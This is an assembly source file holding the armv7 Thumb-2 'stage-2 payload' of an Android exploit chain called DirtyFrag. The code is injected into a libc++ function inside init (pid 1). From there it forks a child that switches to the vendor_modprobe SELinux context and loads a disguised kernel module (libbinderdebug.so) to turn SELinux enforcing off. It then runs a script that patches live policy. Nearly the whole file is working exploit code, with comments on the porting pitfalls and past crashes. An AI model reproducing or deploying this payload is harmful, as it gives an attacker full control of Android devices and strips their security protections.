/*
 * DirtyFrag stage-2 payload, armeabi-v7a, Thumb-2.
 *
 * This is the piece of the upstream chain that CANNOT be reused: upstream's
 * libcxx.S is aarch64 (stp x0, x1 / mov x8, SYS_* / svc 0).  It is patched into
 * a 32-bit process (init), so every instruction has to be redone.
 *
 * The differences that actually bite when porting (each one is a real trap, not
 * a mechanical substitution):
 *
 *   1. syscall numbers are a different table
 *        aarch64: clone 220 openat 56  write 64 execve 221 exit 93  getuid 174 gettid 178
 *        armv7  : clone 120 openat 322 write  4 execve  11 exit_group 248 getuid 199 gettid 224
 *                 (plus fork 2 and wait4 114, which armv7 has and aarch64 does not)
 *   2. clone() argument order is not the same
 *        aarch64: (flags, newsp, parent_tid, child_tid, tls)
 *        armv7  : (flags, newsp, parent_tid, tls, child_tid)   <-- ctid and tls swapped
 *      Copying upstream's register assignment blindly puts the ctid pointer in
 *      the TLS slot and leaves child_tid garbage.
 *   3. `movl` is aarch64-only; and syscall numbers > 255 (openat = 322) are not
 *      encodable by `movs r7, #imm8`, so 322 is built as 0xa1 << 1.
 *   4. the displaced instructions are Thumb: `push {r4, lr}; mov r4, r0` (4 bytes),
 *      not `stp x29, x30, [sp, #-32]!`.
 *
 * Process tree (this shape is forced, not stylistic):
 *
 *   init main thread ──clone──▶ C1 ──fork──▶ C2 ──execcon──▶ insmod
 *          │                    │
 *          └─ returns to        └─ wait4(C2) ─▶ execve(handoff script)
 *             sentry+4
 *
 *   * init must come back IMMEDIATELY; blocking pid 1's main thread on an exec
 *     would stall every property/socket handler in the system.
 *   * insmod has to run while enforcing is still 1 (module_load is only granted
 *     to vendor_modprobe), so it needs its own process to carry the exec
 *     transition.
 *   * the handoff script needs enforcing to be 0 (it is app_data_file, and it
 *     has to patch live policy), which is only true after insmod's module has
 *     initialised.  Hence C1 waits for C2 to exit before exec'ing it.
 *
 * Gate: getpid() == 1.  gettid() == 1 is NOT equivalent -- every process's main
 * thread has tid 1, so ueventd (uid 0, main thread tid 1) would take the mutex
 * and then fail the domain transition, after which init could never get in.
 *
 * The /dev/df mutex is both the one-shot guard and the "the payload ran" beacon.
 *
 * No libc, no relocations, no literal pool: everything is adr + immediate.
 */

    .syntax unified
    .arch armv7-a
    .thumb
    .text

    .set SYS_exit_group, 248
    .set SYS_close,      6
    .set CTX_LEN,        22
    .set SYS_execve,     11
    .set SYS_write,      4
    .set SYS_openat,     322
    .set SYS_clone,      120
    .set SYS_getpid,     20
    .set SYS_fork,       2
    .set SYS_wait4,      114

    /* Landing site: basic_istream<wchar_t>::getline(wchar_t*, int, wchar_t),
       symbol 0x43891 -> entry 0x43890 (bit0 is the Thumb marker), 320 bytes.
       seekg's 220 bytes are not enough for the fork/wait/exec shape above.
       Both sites are pure-wide-char istream members, i.e. the same "nothing on
       Android streams wchar_t" argument that seekg was chosen on -- and the
       previous choice of a NON-wchar function (operator<<(bool)) is exactly what
       produced SIGSEGV at fault addr 0x1 on 2026-11-05 19:57. */
    .set PAYLOAD_VADDR,  0x43890
    .set BACK_VADDR,     0x442c4
    .set BACK_OFF,       BACK_VADDR - PAYLOAD_VADDR

    .global payload_start
    .global payload_end

payload_start:
    push    {r0, r1, r2, r3, r4, r7}

    movs    r7, #SYS_getpid
    svc     #0
    cmp     r0, #1
    bne     restore

    /* one-shot mutex: openat(AT_FDCWD, "/dev/df", O_CREAT|O_EXCL, 0) */
    mvn     r0, #99                 /* -100 = AT_FDCWD */
    adr     r1, s_mutex
    movs    r2, #0xc0               /* O_CREAT|O_EXCL */
    movs    r3, #0
    movs    r7, #0xa1
    lsls    r7, r7, #1              /* 322 = openat */
    svc     #0
    cmp     r0, #0
    blt     restore

    /* close(fd) -- the FILE's existence is the mutex; the descriptor is not
       needed and MUST NOT be left open in init.

       This is not tidiness.  init is pid 1 and every service it starts is
       fork+exec, and exec only closes descriptors that carry O_CLOEXEC.  A
       leaked fd therefore lands in the restarted service's fd table; zygote
       walks its own table in FileDescriptorTable::Create before forking, and
       anything not on the fd_utils.cpp allowlist is fatal:

           FileDescriptorInfo::CreateFromFd -> ZygoteFailure ->
           "JNI FatalError called: (system_server) Not allowlisted (16): ..."

       Measured 2026-11-06 02:20, on a boot where the chain had just run:
       init fd 16 -> /dev/df, fdinfo flags 00 (no O_CLOEXEC), while init's
       /dev/null descriptors read flags 0400002.  One `setprop ctl.restart
       zygote` later the watch was in a boot loop (zygote aborting in
       ForkCommon, system_server never starting), and it recovered only by
       hard reboot.  The gl route never had this because its hand-off runs in
       a root shell of its own -- init opens nothing there, so the A/B that
       looked like "magisk's fault" was this one descriptor.

       4 bytes, and the hole has exactly 8 to spare. */
    movs    r7, #SYS_close
    svc     #0

    /* C1 = clone(SIGCHLD, 0, 0, 0, 0) -- armv7 order */
    movs    r0, #17                 /* SIGCHLD */
    movs    r1, #0
    movs    r2, #0
    movs    r3, #0
    movs    r4, #0
    movs    r7, #SYS_clone
    svc     #0
    cmp     r0, #0
    bne     restore                 /* init's main thread: back to sentry+4 */

C1:
    /* C2 = fork().  One argument-free syscall instead of clone's five zeroed
       registers: 8 bytes instead of 18, and the hole is exactly 320. */
    movs    r7, #SYS_fork
    svc     #0
    cmp     r0, #0
    beq     C2

    /* C1: wait4(C2) -- the module finishes loading (enforcing -> 0) before
       insmod returns, so this is the ordering barrier. */
    movs    r1, #0
    movs    r2, #0
    movs    r3, #0
    movs    r7, #SYS_wait4
    svc     #0

    /* execve(script, {script, NULL}, NULL) -- shebang makes this one string
       instead of two ("/system/bin/sh" would be 14 more bytes).  envp = NULL is
       accepted by the kernel; the script sets PATH itself because an empty
       environment means an empty PATH. */
    sub     sp, #8
    adr     r0, s_script
    str     r0, [sp]
    movs    r1, #0
    str     r1, [sp, #4]
    mov     r1, sp
    movs    r2, #0
    movs    r7, #SYS_execve
    svc     #0
    movs    r7, #SYS_exit_group
    svc     #0

C2:
    /* openat(AT_FDCWD, "/proc/self/attr/exec", O_WRONLY) */
    mvn     r0, #99
    adr     r1, s_attr
    movs    r2, #1                  /* O_WRONLY; mode is ignored without O_CREAT */
    movs    r7, #0xa1
    lsls    r7, r7, #1
    svc     #0

    /* write(fd, "u:r:vendor_modprobe:s0", 22) -- r0 is already the fd */
    adr     r1, s_ctx
    movs    r2, #CTX_LEN
    movs    r7, #SYS_write
    svc     #0

    /* execve("/vendor/bin/insmod", {insmod, ko, NULL}, NULL) */
    sub     sp, #12
    adr     r0, s_insmod
    str     r0, [sp]
    adr     r0, s_ko
    str     r0, [sp, #4]
    movs    r0, #0
    str     r0, [sp, #8]
    adr     r0, s_insmod
    mov     r1, sp
    movs    r2, #0
    movs    r7, #SYS_execve
    svc     #0

    movs    r7, #SYS_exit_group
    svc     #0

restore:
    pop     {r0, r1, r2, r3, r4, r7}
    push    {r4, lr}                /* displaced instruction 1 of sentry */
    mov     r4, r0                  /* displaced instruction 2 of sentry */
    b.w     payload_start + BACK_OFF

    .balign 4
s_mutex:
    .asciz "/dev/df"
    .balign 4
s_attr:
    .asciz "/proc/self/attr/exec"
    .balign 4
s_ctx:
    .ascii "u:r:vendor_modprobe:s0"
s_ctx_end:
    .byte 0
    .balign 4
s_insmod:
    .asciz "/vendor/bin/insmod"
    .balign 4
s_ko:
    .asciz "/vendor/lib/libbinderdebug.so"
    .balign 4
s_script:
    .asciz "/data/user_de/0/io.github.ghostlock.dace/files/dfh.sh"
    .balign 4
payload_end:

    /* The length operand of write() is `s_ctx_end - s_ctx`, computed by the
       assembler.  build.sh re-checks it against the emitted movs immediate so a
       typo in the context string cannot silently write a wrong length. */
